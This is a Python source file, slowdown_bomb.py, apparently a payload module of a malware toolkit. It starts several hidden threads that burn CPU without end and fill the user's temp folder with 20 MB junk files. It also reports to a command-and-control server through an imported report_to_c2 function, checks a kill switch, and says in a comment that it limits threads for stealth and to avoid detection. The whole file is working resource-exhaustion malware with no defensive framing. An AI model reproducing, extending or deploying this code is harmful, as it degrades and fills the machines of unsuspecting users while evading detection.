# slowdown_bomb.py
import sys
import threading
import time
import os
from pathlib import Path
from payloads.core_utils import SYSTEM, report_to_c2

def cpu_burn():
    while True:
        _ = [x**2 for x in range(20000000)]

def disk_trash():
    temp_dir = Path.home() / "AppData" / "Local" / "Temp" if SYSTEM == "windows" else Path("/tmp")
    i = 0
    while True:
        try:
            trash_file = temp_dir / f"trash_{i}.bin"
            with open(trash_file, "wb") as f:
                f.write(os.urandom(20 * 1024 * 1024))  # 20MB junk
            i += 1
        except:
            time.sleep(2)

def slow_down():
    print("[SLOWDOWN] Starting resource abuse...")
    report_to_c2({"event": "slowdown_started"})

    # Reduce thread count for stealth and to avoid immediate detection
    for _ in range(4):
        t = threading.Thread(target=cpu_burn, daemon=True)
        t.start()
    for _ in range(2):
        t = threading.Thread(target=disk_trash, daemon=True)
        t.start()
    # Don't block the main thread forever here if called from launcher
    # But for a payload like this, we'll just let it run in background

def run_slowdown():
    from payloads.killswitch import check_kill_switch
    if check_kill_switch():
        sys.exit(0)
    slow_down()

if __name__ == "__main__":
    run_slowdown()